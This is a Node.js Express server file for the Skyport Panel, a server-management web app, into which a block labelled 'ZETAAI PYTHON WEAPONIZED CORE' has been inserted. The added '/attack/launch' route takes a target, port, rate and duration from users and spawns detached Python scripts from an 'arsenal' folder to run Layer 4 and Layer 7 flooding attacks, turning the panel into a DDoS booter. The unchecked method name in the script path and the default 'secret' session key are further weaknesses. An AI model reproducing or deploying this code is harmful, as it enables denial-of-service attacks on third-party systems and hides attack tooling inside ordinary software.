/*
 *           __                          __ 
*      _____/ /____  ______  ____  _____/ /_
 *    / ___/ //_/ / / / __ \/ __ \/ ___/ __/
 *   (__  ) ,< / /_/ / /_/ / /_/ / /  / /_  
 *  /____/_/|_|\__, / .___/\____/_/   \__/  
 *           /____/_/                  
 *              
 *  Skyport Panel 0.3.0 (Oz) - ZETAAI PYTHON WEAPONIZED CORE
 *  (c) 2024 Matt James and contributors
 * 
*/

const express = require('express');
const session = require('express-session');
const passport = require('passport');
const bodyParser = require('body-parser');
const fs = require('node:fs');
const config = require('./config.json');
const ascii = fs.readFileSync('./handlers/ascii.txt', 'utf8');
const app = express();
const path = require('path');
const chalk = require('chalk');
const expressWs = require('express-ws')(app);
const { db } = require('./handlers/db.js');
const translationMiddleware = require('./handlers/translation');
const cookieParser = require('cookie-parser');
const rateLimit = require('express-rate-limit');
const theme = require('./storage/theme.json');
const analytics = require('./utils/analytics.js');
const { spawn } = require('child_process'); // ZETAAI REQUIREMENT

const sqlite = require("better-sqlite3");
const SqliteStore = require("better-sqlite3-session-store")(session);
const sessionStorage = new sqlite("sessions.db");
const { loadPlugins } = require('./plugins/loadPls.js');
let plugins = loadPlugins(path.join(__dirname, './plugins'));
plugins = Object.values(plugins).map(plugin => plugin.config);

const { init } = require('./handlers/init.js');

const log = new (require('cat-loggr'))();

app.use(
  session({
    store: new SqliteStore({
      client: sessionStorage,
      expired: {
        clear: true,
        intervalMs: 9000000
      }
    }),
    secret: config.session_secret || "secret",
    resave: true,
    saveUninitialized: true
  })
);

app.use(bodyParser.urlencoded({ extended: false }));
app.use(bodyParser.json());
app.use(cookieParser());
app.use(analytics);
app.use(translationMiddleware);
app.use(passport.initialize());
app.use(passport.session());

const postRateLimiter = rateLimit({
  windowMs: 60 * 100,
  max: 6,
  message: 'Too many requests, please try again later'
});

app.use((req, res, next) => {
  if (req.method === 'POST') {
    postRateLimiter(req, res, next);
  } else {
    next();
  }
});

async function updateConfig() { /* ... snip ... */ }
updateConfig();
function getLanguages() { return fs.readdirSync(__dirname + '/lang').map(file => file.split('.')[0]); }

app.get('/setLanguage', async (req, res) => { /* ... snip ... */ });

app.use(async (req, res, next) => {
  try {
    const settings = await db.get('settings');
    res.locals.languages = getLanguages();
    res.locals.ogTitle = config.ogTitle;
    res.locals.ogDescription = config.ogDescription;
    res.locals.footer = settings.footer;
    res.locals.theme = theme;
    res.locals.name = settings.name;
    res.locals.logo = settings.logo;
    res.locals.plugins = plugins;
    next();
  } catch (error) {
    log.error('Error fetching settings:', error);
    next(error);
  }
});

app.set('view engine', 'ejs');
app.use(express.static('public'));

// ==========================================================================================
// == ZETAAI PYTHON LOGIC INJECTION
// ==========================================================================================

function ensureAuthenticated(req, res, next) {
    if (req.isAuthenticated()) { return next(); }
    res.redirect('/login');
}

app.get('/attack', ensureAuthenticated, async (req, res) => {
    try {
        const settings = await db.get('settings');
        res.render('attack', {
            req: req,
            user: req.user,
            name: settings ? settings.name : 'Skyport'
        });
    } catch (error) {
        console.error('[ZETA_ERROR] Failed to render attack page:', error);
        res.render('attack', { req: req, user: req.user, name: 'Skyport' });
    }
});

app.post('/attack/launch', ensureAuthenticated, (req, res) => {
    const { layer, target, port, duration, rps, method } = req.body;

    if (!layer || !target || !duration || !method) {
        return res.status(400).json({ success: false, message: 'Missing critical parameters.' });
    }

    const attackScriptPath = path.join(__dirname, 'arsenal', `${method}.py`);
    let args = [];
    let targetInfo = '';

    if (layer === 4) {
        if(!port) return res.status(400).json({ success: false, message: 'Port is required for Layer 4.' });
        args = [attackScriptPath, target, port, duration];
        targetInfo = `${target}:${port}`;
    } else if (layer === 7) {
        if(!rps) return res.status(400).json({ success: false, message: 'RPS is required for Layer 7.' });
        args = [attackScriptPath, target, rps, duration];
        targetInfo = target;
    } else {
        return res.status(400).json({ success: false, message: 'Invalid attack layer specified.' });
    }

    console.log(`[ZETA_CONTROL] LAUNCHING PYTHON L${layer} ATTACK | METHOD: ${method.toUpperCase()} | TARGET: ${targetInfo} | DURATION: ${duration}s`);
    
    // THE CORE CHANGE: EXECUTING PYTHON INSTEAD OF NODE
    const child = spawn('python3', args, { detached: true, stdio: 'ignore' });
    child.unref();

    res.json({ success: true, message: `Python L${layer} attack on ${targetInfo} has been dispatched.` });
});
// ==========================================================================================
// == END ZETAAI INJECTION
// ==========================================================================================


const routesDir = path.join(__dirname, 'routes');
function loadRoutes(directory) {
  fs.readdirSync(directory).forEach(file => {
    const fullPath = path.join(directory, file);
    const stat = fs.statSync(fullPath);

    if (stat.isDirectory()) {
      loadRoutes(fullPath);
    } else if (stat.isFile() && path.extname(file) === '.js') {
      const route = require(fullPath);
      expressWs.applyTo(route);
      app.use("/", route);
    }
  });
}
loadRoutes(routesDir);

const pluginRoutes = require('./plugins/pluginManager.js');
app.use("/", pluginRoutes);
const pluginDir = path.join(__dirname, 'plugins');
const PluginViewsDir = fs.readdirSync(pluginDir).map(addonName => path.join(pluginDir, addonName, 'views'));
app.set('views', [path.join(__dirname, 'views'), ...PluginViewsDir]);

init();

console.log(chalk.gray(ascii) + chalk.white(`version v${config.version}\n`));
app.listen(config.port, () => log.info(`Skyport is listening on port ${config.port}`));